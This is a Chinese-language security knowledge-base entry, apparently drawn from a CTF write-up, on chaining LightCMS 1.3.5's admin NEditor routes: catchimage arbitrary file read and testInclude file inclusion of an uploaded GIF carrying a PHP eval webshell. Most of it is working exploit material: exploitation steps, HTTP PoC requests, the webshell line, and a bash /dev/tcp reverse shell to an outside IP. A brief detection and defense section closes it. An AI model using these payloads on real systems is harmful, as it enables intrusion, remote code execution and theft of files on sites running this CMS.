---
id: web-php-file-inclusion-lightcms-neditor-catchimage-testinclude-rce
title: LightCMS 后台 NEditor 链：catchimage 任意文件读取 + testInclude 包含上传图片一句话 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: lightcms-neditor-catchimage-file-read-testinclude-lfi
tags:
- lightcms
- php
- laravel
- neditor
- file-inclusion
- arbitrary-file-read
- rce
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V903
  verified_at: '2026-11-17T12:37:15+08:00'
  notes: 已对照原文+图01/02/03/04/06核对：/admin/neditor/serve/catchimage 任意文件读取（图04 响应 source=/flag_d0z3r、state=SUCCESS，原文另用它读 NEditorController.php）、/admin/neditor/serve/testInclude 的 file=./upload/image/202105/iAWvVAZTHl35fVW29B5zk6iLh6G7K5tDQXL0PaX9.gif 与 1=system(...) 包含执行（图02）、内容管理上传封面图（图01）、根目录 /flag_d0z3r 与 flag（图03）、目标 LightCMS-1.3.5（图06）均一致；上传图片内嵌 <?php eval($_POST[1]);?> 为按 1= 参数推断的常见实现。dedup 近邻 UEditor catchimage/shirnecms 等为不同产品/不同机制，非同链。原文 1.3.5 为目标环境版本非受影响区间，affected_versions 不设。PoC 未在本机复跑。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-lightcms-neditor-catchimage-testinclude-rce/
draft: false
kb_aliases:
- LightCMS 后台 RCE
- NEditor catchimage 任意文件读取
- testInclude 文件包含
- LightCMS 1.3.5
- neditor/serve/testInclude
---

## 一句话结论

LightCMS 后台的 NEditor 组件存在两个可串联的问题：`/admin/neditor/serve/catchimage` 可把任意本地文件复制到 Web 可访问的 upload 目录并返回下载 URL（任意文件读取），`/admin/neditor/serve/testInclude` 又会 `include` 用户可控的 `file` 路径；在文章封面处上传一个内容为 `<?php eval($_POST[1]);?>` 的 GIF 图片后，向 testInclude 提交 `file=./upload/image/....gif` 与 `1=system(...)`，图片被当作 PHP 包含执行，直接 getshell。

## 原理

- **catchimage 任意文件读取**：该接口接收 `file` 参数，把指向的本地文件复制（或抓取）到 `/upload/image/<日期>/<随机名>` 并返回 JSON：`{"url":"http://light.local/upload/image/...","source":"/flag_d0z3r","state":"SUCCESS"}`。攻击者可直接读取任意可读文件（源码、配置、flag），再访问返回的 url 取内容；文章用它读取了 `app/Http/Controllers/Admin/NEditorController.php` 源码。
- **testInclude 文件包含**：审计发现该路由会把用户传入的 `file` 交给 PHP `include`；包含目标可由攻击者指定为 upload 目录下自己上传的图片。
- **上传图片承载 PHP**：LightCMS 内容管理允许上传文章封面图，服务端只校验图片类型/后缀而不清洗内容；上传内容为 `<?php eval($_POST[1]);?>` 的 `.gif`（或图片马）即可把 PHP 代码放进 Web 目录。
- **为什么能 RCE**：`include` 按路径执行文件内容，不关心扩展名；包含图片后其中的 `<?php eval($_POST[1]);?>` 被执行，POST 参数 `1` 的值作为 PHP 代码 eval，从而执行任意命令/反弹 shell。
- **为什么成立**：两个接口都在管理员后台但只依赖后台会话，没有对文件路径/内容做白名单；上传点与包含点位于同一可控目录。

## 触发条件

- 目标为 LightCMS（原文版本 1.3.5），已获得后台管理员账号（本例凭据由比赛提供）。
- NEditor 的 `catchimage`、`testInclude` 路由可访问，后台具备文章封面等图片上传功能。
- 上传目录位于 Web 可访问路径且 `include` 能读取该路径；PHP 进程对文件可读。
- 目标未禁用 `include`/`eval` 或对上传内容做 PHP 代码查杀。

## 利用步骤

1. 登录后台（如 `dozer/dozer123`），在「内容管理 → 文章 → 新增文章」上传封面图，文件内容为 `<?php eval($_POST[1]);?>`，记录返回的 `./upload/image/日期/文件名` 路径。
2. （可选，源码审计）向 `POST /admin/neditor/serve/catchimage` 提交 `file=/var/www/html/app/Http/Controllers/Admin/NEditorController.php`，访问响应中的 `url` 读取源码，确认 `testInclude` 的文件包含实现。
3. 向 `POST /admin/neditor/serve/testInclude` 提交 `file=./upload/image/202105/<上传文件>` 与 `1=system('bash -i >& /dev/tcp/<vps>/<port> 0>&1');`。
4. VPS 监听收到反弹 shell，读取 `/flag_d0z3r` 等目标文件。
5. 非预期变体：直接 `catchimage` 提交 `file=/flag_d0z3r`，访问返回 url 即可读取 flag，无需 RCE。

## PoC

```http
POST /admin/neditor/serve/testInclude HTTP/1.1
Host: target
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded

1=system('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1');&file=./upload/image/202105/iAWvVAZTHl35fVW29B5zk6iLh6G7K5tDQXL0PaX9.gif
```

```http
POST /admin/neditor/serve/catchimage HTTP/1.1
Host: target
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded

file=/flag_d0z3r
```

响应 `{"url":"http://light.local/upload/image/202105/<随机名>","source":"/flag_d0z3r","state":"SUCCESS"}`，访问 url 得到文件内容。原文在目标环境完成 RCE 并读取 flag；PoC 未在本机复跑。

## 变体与关联

- **任意文件读取单独利用**：catchimage 的复制行为本身就是完整任意文件读取，可读源码、配置、flag；无需 testInclude。
- **上传点变体**：文章封面、头像、附件等任何落到 upload 目录的上传点都可承载 PHP 内容；也可用图片马配合文件包含。
- **同类链**：[[web-php-file-inclusion-editor-file-get-contents-uploads-prefix-traversal]]（编辑器上传目录前缀 + ../ 读取）、[[web-php-file-inclusion-kindeditor-file-manager-json-root-traversal]]（KindEditor 目录遍历）。
- 边界：无后台会话、路由被移除、上传目录无法被 include、内容被查杀时失败；LightCMS 新版本可能已修复。

## 检测与防御

- 检测：访问 `neditor/serve/catchimage`、`testInclude` 的异常请求；upload 目录出现含 `<?php` 的图片/脚本；日志中出现对 upload 下文件的 include 行为。
- 防御：升级/移除 NEditor 的 catchimage/testInclude 危险路由；对上传文件做内容检测与重编码；upload 目录禁止脚本解析；文件包含路径白名单化（realpath + 固定目录）。
